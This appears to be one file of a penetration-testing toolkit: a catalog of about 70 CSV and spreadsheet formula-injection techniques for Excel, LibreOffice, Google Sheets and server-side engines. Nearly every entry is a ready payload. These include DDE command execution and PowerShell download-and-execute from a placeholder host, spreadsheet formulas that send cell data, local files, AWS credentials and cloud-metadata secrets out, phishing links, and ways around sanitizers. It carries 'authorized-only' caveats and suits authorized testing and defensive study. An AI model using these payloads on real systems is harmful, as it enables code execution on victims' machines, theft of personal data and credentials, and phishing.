# CSV / Formula Injection Technique Catalog (60+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete payload,
the **engine(s)** it works in, and when to use it. Grouped §A–§I. Foundation is OWASP
CSV Injection / WSTG + CWE-1236; advanced entries draw on James Kettle's work on the OWASP
entry, Bishop Fox's server-side spreadsheet-injection research, NotSoSecure's exfil work,
PayloadsAllTheThings, and the vendor formula docs. Replace command-exec/DDE PoCs with
benign ones (`=1+1`, your own canary host) in client work, and mark DDE/RCE
**lab/authorized-only**.

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal. Engines:
**XL**=Excel · **LO**=LibreOffice/OpenOffice Calc · **GS**=Google Sheets · **NM**=Apple
Numbers · **SS**=server-side headless engine.

> **Count check:** §A 7 · §B 8 · §C 10 · §D 12 · §E 6 · §F 5 · §G 4 · §H 11 · §I 7 =
> **70** distinct techniques. This is a smaller vulnerability class than XSS/SQLi; 70 is
> reached by enumerating every trigger char × engine × impact (exfil/RCE/read/SSRF/
> phishing) × sanitizer-bypass permutation, with **no padding** — each entry is a
> genuinely distinct payload/engine/impact combination. Pick by engine (`01`/`04`) and
> injection point (`02`).

---

## §A — Detection & confirmation primitives (benign)

Prove the cell is evaluated as a formula *before* firing anything with impact. Open the
**actual downloaded export** in the engine your victim uses.

**▸ A1. Arithmetic eval probe ★.** The universal, harmless confirmation. [XL/LO/GS/NM]
```
=1+1            (cell shows 2 ⇒ formula ran; shows "=1+1" ⇒ text/neutralized)
```

**▸ A2. Per-field unique marker.** Tie a rendered result to a specific source field so a
fire tells you *which* column is live. [XL/LO/GS/NM]
```
=1+1+csvinj_‹fieldname›        ' or: ="csvinj_‹field›_"&(1+1)
```

**▸ A3. Function-identity probe.** Distinguishes "formula ran" from a coincidental `2`.
[XL/LO/GS/NM]
```
=SUM(1,1)        =NOW()        =TODAY()        =CONCATENATE("a","b")
```

**▸ A4. Reflection/escape probe.** Shows exactly how the exporter serialized your quotes
and separators (did it wrap in `"`, double internal quotes, prepend `'`?).
```
=1+2";=1+2       =1+2'" ;,=1+2      (inspect the raw CSV bytes of the output)
```

**▸ A5. Server-side-evaluation probe ★.** If a preview/convert service renders a computed
value instead of literal text, the engine runs on the *target's* box (→ §I). [SS]
```
=1+1   /   =NOW()   in an uploaded/stored cell → rendered output shows 2 / a timestamp
```

**▸ A6. Out-of-band blind probe ★.** For second-order/blind exports you never see: a
low-impact callout to your own host. A hit proves the field reached an engine that fetches.
```
=IMPORTXML("http://‹CANARY›.oast.site/?f=‹field›","//a")      (GS)
=WEBSERVICE("http://‹CANARY›.oast.site/?f=‹field›")           (LO/legacy XL)
=HYPERLINK("http://‹CANARY›.oast.site/?f=‹field›","view")     (all; needs a click)
```

**▸ A7. Save-and-reopen regression probe ★.** The single most important triage step: a
neutralized export can become live after Excel resaves it. Open, Save As CSV, reopen.
```
# If '=1+1 (quoted/escaped on first open) renders 2 after save+reopen ⇒ neutralizer is
# defeated by Excel's own round-trip (see §H5).
```

---

## §B — Trigger characters & cell breakout

How a cell becomes a formula. Each lead is also a blocklist consideration (`§H`).

**▸ B1. `=` lead.** The canonical formula trigger. [XL/LO/GS/NM]
```
=cmd|'/c calc'!A1          =HYPERLINK("http://‹host›","x")
```

**▸ B2. `+` lead.** Formula lead everywhere; survives blocklists that only drop `=`.
[XL/LO/GS/NM]
```
+cmd|'/c calc'!A1          +HYPERLINK("http://‹host›","x")
```

**▸ B3. `-` lead.** Formula lead; `-1+‹formula›`. ⚑ A legitimate negative number also
leads with `-`, so blocklists that strip `-` corrupt real data — exporters often allow it.
```
-1+cmd|'/c calc'!A1
```

**▸ B4. `@` lead.** Excel name/function sigil; reaches `cmd` in DDE and makes the cell
look benign. [XL/LO]
```
@SUM(1+1)*cmd|'/C calc'!A0
```

**▸ B5. Leading TAB (0x09).** The engine strips a leading tab, then parses the next char
as the formula lead — slips past "first char must not be `= + - @`" filters. [XL/LO]
```
‹0x09›=cmd|'/c calc'!A1        (literal tab byte, then =)
```

**▸ B6. Leading CR/LF (0x0D/0x0A).** Same mechanism with carriage return / line feed,
typically inside a quoted field. [XL/LO]
```
"‹0x0D›=cmd|'/c calc'!A1"
```

**▸ B7. Separator breakout (mid-row) ★.** When your value is concatenated mid-row, inject
a field separator to end the current cell and start a new one with a trigger char.
```
‹benign›,=cmd|'/c calc'!A1          ‹benign›;=HYPERLINK(...)        ‹benign›‹0x09›=...
```

**▸ B8. Quote breakout.** When the exporter quotes fields, inject `"` to close/re-open
quoting and position your formula at a cell boundary.
```
‹benign›","=cmd|'/c calc'!A1          x"";=1+1
```

---

## §C — Excel/Calc DDE command execution

Dynamic Data Exchange launches an external program. ⚑ **lab/authorized-only** — runs code
on the opener's workstation. ⚑ Disabled by default in modern Excel (2017 DDE advisory);
needs "DDE Server Launch" enabled, an old build, or the victim clicking through
Protected-View + "enable content" + the DDE "start application?" prompt(s). [XL/LO]

**▸ C1. Canonical `cmd` launch ★.** Program name `|` string-literal `!` cell-ref.
```
=cmd|'/c calc'!A1          =cmd|'/C calc.exe'!A0
```
⚑ The DDE server can be **any program on `PATH`**, not only `cmd`.

**▸ C2. Quoted cell-reference variant.** Some parsers prefer a quoted anchor.
```
=cmd|'/C calc'!'A1'
```

**▸ C3. Data-looking prefix (`+`/`-`/`@`/arithmetic).** Keep the cell passing "looks like
a number/formula result" checks while still reaching DDE.
```
@SUM(1+1)*cmd|'/C calc'!A0        =2+5+cmd|' /C calc'!A0
=AAAA+BBBB-CCCC&"Hello"/12345&cmd|'/c calc.exe'!A
=cmd|'/c calc.exe'!A*cmd|'/c calc.exe'!A
```

**▸ C4. PowerShell download-and-exec ★.** The real-world RCE payload (stage a shell).
```
=cmd|'/C powershell IEX(wget http://‹YOUR-HOST›/shell.exe)'!A0
=cmd|'/c powershell -w hidden $e=(New-Object System.Net.WebClient).DownloadString('http://‹YOUR-HOST›/a')'!A0
```

**▸ C5. `rundll32` / LOLBin launch.** Alternate launcher when `cmd` is filtered/monitored.
```
=rundll32|'URL.dll,OpenURL calc.exe'!A
=rundll321234567890abcdefghijklmnopqrstuvwxyz|'URL.dll,OpenURL calc.exe'!A
```

**▸ C6. `MSEXCEL` alternate DDE service.** Yields a *friendlier* trust dialog than `cmd`
(easier social engineering through the prompt). [XL]
```
=MSEXCEL|'\..\..\..\Windows\System32\regsvr32 /s /n /u /i:http://‹host›/x.sct scrobj.dll'!A1
```

**▸ C7. `DDE()` function form ★.** The explicit function, works where the `|` syntax is
sanitized; primary form in LibreOffice. [XL/LO]
```
DDE("cmd";"/C calc";"!A0")A0        =DDE("cmd";"/C calc";"__DdeLink__")
```

**▸ C8. Whitespace/char padding (dictionary-filter evasion) ★.** Ignored spaces between
tokens break naive string blocklists.
```
=         cmd|'/c calc.exe'!A
=    C    m D                    |        '/        c       c  al  c      .  e  x  e  '   !   A
```

**▸ C9. Concatenated/obfuscated DDE.** Build the command string from pieces/`CHAR()` to
dodge keyword matching.
```
=cmd|'/c '&CHAR(99)&CHAR(97)&CHAR(108)&CHAR(99)&'.exe'!A1
```

**▸ C10. Remote DDE delivery (Power Query / RTD).** A small file pulls the real DDE
payload from a remote source, so static scanners don't see the command (Mimecast/Microsoft
Power Query research). [XL]
```
# .csv/.xlsx references an external Power Query / RTD source that returns the DDE payload
```

---

## §D — Data exfiltration

Ship cell contents (often *other users'* PII in the same export) to your host. Lowest-
friction *real* impact.

**▸ D1. `HYPERLINK` adjacent-cell exfil ★.** Renders a clickable link; the URL carries
neighbouring cell data. One click, no other prompt — works in every engine. [XL/LO/GS/NM]
```
=HYPERLINK("http://‹YOUR-HOST›/l?x="&A1&","&B1,"Click to view report")
```

**▸ D2. `WEBSERVICE` GET exfil ★.** Fetches a URL built from cell data — fires on open
(after the link/update prompt). [LO; legacy XL 2013–2016]
```
=WEBSERVICE("http://‹YOUR-HOST›/l?x="&A1)
```

**▸ D3. `WEBSERVICE` + `CONCATENATE`/range.** Exfiltrate many cells in one request. [LO]
```
=WEBSERVICE(CONCATENATE("http://‹YOUR-HOST›/l?x=",A1,B1,C1))
=WEBSERVICE("http://‹YOUR-HOST›/l?x="&JOIN(",",A2:A1000))
```

**▸ D4. `IMPORTXML` exfil ★.** Google Sheets fetches an attacker URL with data appended;
fires on first external-access approval, then recalcs. [GS]
```
=IMPORTXML(CONCAT("http://‹YOUR-HOST›/?v=",CONCATENATE(A2:E2)),"//a")
```

**▸ D5. `IMPORTDATA` exfil (the Bishop Fox pattern) ★.** Join a range and POST-as-GET it.
[GS]
```
=IFERROR(IMPORTDATA(CONCAT("http://‹YOUR-HOST›/save/",JOIN(",",B3:B18))),"")
```

**▸ D6. `IMPORTHTML` exfil.** Fetches a table/list from an attacker URL carrying data. [GS]
```
=IMPORTHTML(CONCAT("http://‹YOUR-HOST›/?v=",A1),"table",1)
```

**▸ D7. `IMPORTFEED` exfil.** RSS/Atom fetcher repurposed as an egress channel. [GS]
```
=IMPORTFEED(CONCAT("http://‹YOUR-HOST›/rss?v=",A1))
```

**▸ D8. `IMAGE` silent-fetch exfil ★.** `IMAGE()` fetches a URL to render a picture — no
click needed; the GET carries the data. The quietest Sheets exfil. [GS]
```
=IMAGE("http://‹YOUR-HOST›/p.png?x="&A1)
```

**▸ D9. `IMPORTRANGE` cross-document pull.** Pull data from another sheet the victim can
access into a cell you later exfiltrate (or reference a private doc URL). [GS]
```
=IMPORTRANGE("‹PRIVATE-SHEET-URL›","Sheet1!A1:Z100")
```

**▸ D10. `IFERROR` error-suppression wrapper ★.** Wrap any exfil so failures don't surface
to the victim and the sheet looks clean. [LO/GS]
```
=IFERROR(WEBSERVICE("http://‹YOUR-HOST›/?x="&A1),"")
```

**▸ D11. Recalc live-streaming ★.** Formulas re-evaluate when a dependent cell changes, so
an exfil formula referencing a live range **streams every edit** to you (Bishop Fox). [GS/LO]
```
=IMAGE("http://‹YOUR-HOST›/p?x="&TEXTJOIN(",",1,A:A))   (re-fires as column A changes)
```

**▸ D12. Whole-range squeeze.** Collapse a whole column/table into one URL parameter.
```
=HYPERLINK("http://‹YOUR-HOST›/l?x="&TEXTJOIN("|",TRUE,A1:A500),"open")
```

---

## §E — Google Sheets SSRF / import-function abuse

The `IMPORT*`/`IMAGE` functions fetch URLs server-side. External (from Google) by default;
**internal** when the sheet is evaluated by a server-side engine on the target's network
(→ §I). ⚑ GS prompts for external-access the first time, then recalcs silently. [GS/SS]

**▸ E1. `IMPORTXML` SSRF ★.** Force a request to an arbitrary URL.
```
=IMPORTXML("http://‹INTERNAL-OR-CANARY›/","//a")
```

**▸ E2. `IMPORTDATA` SSRF.** Simpler fetch, no XPath needed.
```
=IMPORTDATA("http://‹INTERNAL-OR-CANARY›/")
```

**▸ E3. `IMAGE` blind SSRF.** Silent GET; good for blind confirmation via your logs.
```
=IMAGE("http://‹INTERNAL-OR-CANARY›/ping.png")
```

**▸ E4. `IMPORTHTML`/`IMPORTFEED` SSRF.** Extra functions for filter diversity.
```
=IMPORTHTML("http://‹INTERNAL›/","table",1)      =IMPORTFEED("http://‹INTERNAL›/feed")
```

**▸ E5. Cloud-metadata SSRF ★.** When evaluated server-side, hit the metadata endpoint.
⚑ **authorized-only.** [SS]
```
=IMPORTDATA("http://169.254.169.254/latest/meta-data/iam/security-credentials/")
=IMPORTXML("http://metadata.google.internal/computeMetadata/v1/","//a")
```

**▸ E6. Blind SSRF/exfil confirmation via DNS/collaborator.** HTTP may be filtered while
DNS resolves — point at a unique collaborator subdomain and watch for the lookup.
```
=IMPORTXML("http://‹UNIQUE›.oast.site/","//a")        (a DNS hit confirms egress)
```

---

## §F — Local file read

⚑ **lab/authorized-only.** [LO primarily; XL legacy; SS]

**▸ F1. LibreOffice `WEBSERVICE("file://")` read ★.** Read a local file into a cell.
```
=WEBSERVICE("file:///etc/passwd")           =WEBSERVICE("file:///C:/Windows/win.ini")
```

**▸ F2. Read-then-exfil chain ★.** Wrap the file read in an outbound request to ship it.
```
=WEBSERVICE(CONCATENATE("http://‹YOUR-HOST›/f?d=",ENCODEURL(WEBSERVICE("file:///etc/passwd"))))
```

**▸ F3. DDE file-dump.** Use the command channel to read+exfil a file. [XL/LO]
```
=cmd|'/c type C:\Users\‹user›\.aws\credentials > \\‹YOUR-HOST›\s\out'!A1
```

**▸ F4. Excel legacy external-reference / RTD read.** Reference another workbook/path so
its contents load into the sheet (older builds / with links enabled). [XL]
```
='file:///C:/path/[secret.xlsx]Sheet1'!A1
```

**▸ F5. Server-side file read ★.** Headless LibreOffice/engine reads the *server's* disk
(`/etc/passwd`, app config, cloud creds) when it evaluates your cell. ⚑ **authorized-only.** [SS]
```
=WEBSERVICE(CONCAT("http://‹YOUR-HOST›/f?d=",ENCODEURL(WEBSERVICE("file:///var/www/.env"))))
```

---

## §G — Hyperlink phishing

`HYPERLINK` gives full control of a link's **display text** and target inside a document
the victim trusts — no prompt, needs a click. [XL/LO/GS/NM]

**▸ G1. Credential-phish link ★.** Benign-looking text, attacker destination.
```
=HYPERLINK("http://‹YOUR-HOST›/login","⚠ Action required: re-verify your account")
```

**▸ G2. Malware-delivery link.** Point at a payload download disguised as a report/invoice.
```
=HYPERLINK("http://‹YOUR-HOST›/Invoice_Q4.xlsm","Download updated invoice")
```

**▸ G3. Data-bearing phish (exfil + phish).** Pre-fill the phishing form with the victim's
own cell data to make it convincing while leaking it.
```
=HYPERLINK("http://‹YOUR-HOST›/verify?email="&A1,"Confirm your details")
```

**▸ G4. Mass/overlay link.** Fill a whole column or a wide cell so any click in the region
hits your link (higher click-through on a shared export).
```
=HYPERLINK("http://‹YOUR-HOST›","                     Open report                     ")
```

---

## §H — Sanitizer / neutralization bypass

Defeat naive defenses. Full detail in `05`.

**▸ H1. Leading `+ - @` when only `=` is blocked ★.** The most common broken blocklist.
```
+cmd|'/c calc'!A1        -1+HYPERLINK(...)        @SUM(1+1)*cmd|'/c calc'!A0
```

**▸ H2. Leading TAB (0x09) ★.** Stripped by the engine, remainder parsed as a formula —
beats "first char ∈ {= + - @}" checks that don't include tab.
```
‹0x09›=cmd|'/c calc'!A1
```

**▸ H3. Leading CR/LF (0x0D/0x0A).** Same, inside a quoted field.
```
"‹0x0D›=HYPERLINK("http://‹host›","x")"
```

**▸ H4. Leading-space trick.** A neutralizer that only inspects/allows after a leading
space; some engines still evaluate, and some strip the space before the function name.
```
‹space›=cmd|'/c calc'!A1          (pairs with C8 intra-formula padding)
```

**▸ H5. Save-and-reopen reactivation ★★.** Excel removes the exporter's wrapping quotes /
doubled quotes / even the `'` prefix when the file is saved as CSV and reopened, turning a
"neutralized" cell back into a live formula (OWASP/CWE). Always test this.
```
# Exporter wrote: "'=cmd|'/c calc'!A1"  →  after Save As CSV + reopen  →  =cmd|'/c calc'!A1 (live)
```

**▸ H6. Numeric/`=`-arithmetic prefix past "must look numeric" checks.** Pass validators
that require a numeric-looking value while still executing.
```
=2+5+cmd|'/C calc'!A0        -1+1+WEBSERVICE("http://‹host›/?x="&A1)
```

**▸ H7. Full-width Unicode leads ★.** Locale normalization turns `＝ ＋ － ＠` (U+FF1D/
FF0B/FF0D/FF20) into ASCII triggers, bypassing ASCII-only blocklists (OWASP locale note).
```
＝cmd|'/c calc'!A1        ＝HYPERLINK("http://‹host›","x")
```

**▸ H8. Separator/quote breakout past "first cell only" neutralizers ★.** Many sanitizers
only prefix the *first* character of a field; inject a separator so your formula starts a
*new* cell that was never inspected (`B7`/`B8`).
```
‹benign›,=cmd|'/c calc'!A1        ‹benign›","=HYPERLINK(...)
```

**▸ H9. Single-quote-prefix failure cases.** The `'` defense fails when: it's applied to
the wrong column; only the first row; stripped on reopen (H5); or the field is later
re-concatenated so the `'` no longer leads.
```
# e.g. value stored as '=X, then template renders  "prefix "&value  →  prefix '=X (not leading ' anymore)
```

**▸ H10. Intra-formula padding/`CHAR()` obfuscation ★.** Break keyword/dictionary WAF-style
blocklists that scan the value for `cmd`/`WEBSERVICE`/`IMPORT`.
```
=         cmd|'/c calc.exe'!A        =WEB&""&SERVICE(...)    (not valid) → use CHAR(): see C9
=IMPORTXML(CONCAT(CHAR(104),"ttp://‹host›/"),"//a")
```

**▸ H11. Decode-after-sanitize.** The app neutralizes, then a later stage URL/HTML-decodes
the value so your trigger char reappears at position 0 (double-decoding/round-trip).
```
%3Dcmd|'/c calc'!A1      (if the export path URL-decodes %3D → '=' after the lead-char check)
```

---

## §I — Server-side spreadsheet injection (SSSI)

When the **target's own** engine evaluates your cell (preview/convert/ingest). No victim,
no prompt. ⚑ **authorized-only.** Based on Bishop Fox's "Server-Side Spreadsheet
Injection" research. [SS]

**▸ I1. Server-side eval detection ★.** Confirm the engine computes on their box.
```
=1+1   /   =NOW()   /   =SUM(1,2)   → rendered output shows a computed value, not text
```

**▸ I2. Internal SSRF.** Reach services unreachable from outside.
```
=WEBSERVICE("http://‹INTERNAL-HOST›:‹port›/")        =IMPORTDATA("http://‹INTERNAL›/")
```

**▸ I3. Cloud-metadata credential theft ★.** Read the instance role creds, exfil them.
```
=WEBSERVICE("http://169.254.169.254/latest/meta-data/iam/security-credentials/‹role›")
```

**▸ I4. Server-side local file read.** Read the app's secrets from the server disk (`F5`).
```
=WEBSERVICE(CONCAT("http://‹YOUR-HOST›/?d=",ENCODEURL(WEBSERVICE("file:///proc/self/environ"))))
```

**▸ I5. Server-side DDE → RCE ★.** If the server runs Excel/Calc with DDE, adapt the
client DDE payload to execute on the server (Bishop Fox).
```
=cmd|'/c powershell -w hidden $e=(New-Object System.Net.WebClient).DownloadString('http://‹YOUR-HOST›/a');IEX $e'!A1
```

**▸ I6. DNS-shell via chunked DDE ★.** DDE string literals cap at 255 chars; split a
Base64 payload across cells, `echo`/`set /p` each chunk to a file, then run it (Bishop Fox).
```
=cmd|'/c echo ‹b64-chunk-n›>> %TEMP%\p.b64'!A1
=cmd|'/c certutil -decode %TEMP%\p.b64 %TEMP%\p.ps1 & powershell -e ...'!A1
```

**▸ I7. Locate a writable directory (`INFO`/`CELL`).** Find the working/doc directory for
staging the chunked payload.
```
=INFO("directory")        =CELL("filename")
```

---

## Choosing fast

- First: **open the real export** and run **A1** (`=1+1`). Renders `2`? live. Literal? → §H.
- Know the engine? **GS** → §D4–D11 / §E (exfil+SSRF); **LO** → §D2/§F (exfil+file read);
  **XL** → §C (DDE RCE) + §D1 (`HYPERLINK`); **NM** → §G (phishing only).
- Blind/second-order export you can't see? → **A6** + §D/§E out-of-band to your host.
- A neutralizer is present? → §H, and always run **A7** (save-and-reopen).
- A preview/convert service computed your cell? → §I (SSRF/metadata/RCE, no victim).
- Framing the report? → `06` (honest severity + preconditions).
